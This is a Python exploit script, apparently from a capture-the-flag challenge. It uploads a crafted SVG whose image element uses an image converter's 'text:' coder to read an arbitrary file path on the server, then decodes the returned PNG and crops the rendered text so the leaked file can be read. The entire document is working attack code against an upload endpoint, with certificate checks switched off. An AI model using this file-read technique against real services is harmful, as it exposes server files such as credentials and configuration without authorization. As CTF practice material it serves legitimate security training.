#!/usr/bin/env python3
"""Render a file via text: coder, 16-bit aware, binarize, save croppable PNG."""
import base64,re,sys,warnings,requests,numpy as np
from io import BytesIO
from PIL import Image
warnings.filterwarnings("ignore")
URL="https://sj20riah2597.boroctf.com/upload"

def post_svg(svg):
    r=requests.post(URL,files={"file":("r.svg",svg,"image/svg+xml")},verify=False,timeout=90)
    m=re.search(rb'data:image/png;base64,([A-Za-z0-9+/=]+)',r.content)
    if not m: return None,r
    return base64.b64decode(m.group(1)),r

def render(path,w=1700,h=2600):
    svg=(f'<svg width="{w}" height="{h}" xmlns="http://www.w3.org/2000/svg" '
         f'xmlns:xlink="http://www.w3.org/1999/xlink">'
         f'<image width="{w}" height="{h}" xlink:href="text:{path}"/></svg>')
    return post_svg(svg)

def to_bin(png, out):
    a=np.array(Image.open(BytesIO(png))).astype(np.float32)
    mask=a<60000
    if not mask.any():
        print("  [blank]"); return None
    ys=np.where(mask.any(axis=1))[0]; xs=np.where(mask.any(axis=0))[0]
    o=np.where(a<60000,0,255).astype(np.uint8)
    c=o[max(0,ys.min()-5):ys.max()+5, max(0,xs.min()-5):xs.max()+5]
    Image.fromarray(c).save(out)
    print(f"  text rows {ys.min()}-{ys.max()} cols {xs.min()}-{xs.max()} -> {out} {c.shape}")
    return c

if __name__=="__main__":
    path=sys.argv[1]; out=sys.argv[2] if len(sys.argv)>2 else "o.png"
    w=int(sys.argv[3]) if len(sys.argv)>3 else 1700
    h=int(sys.argv[4]) if len(sys.argv)>4 else 2600
    png,resp=render(path,w,h)
    print("status",resp.status_code,"png",len(png) if png else None)
    if png: to_bin(png,out)
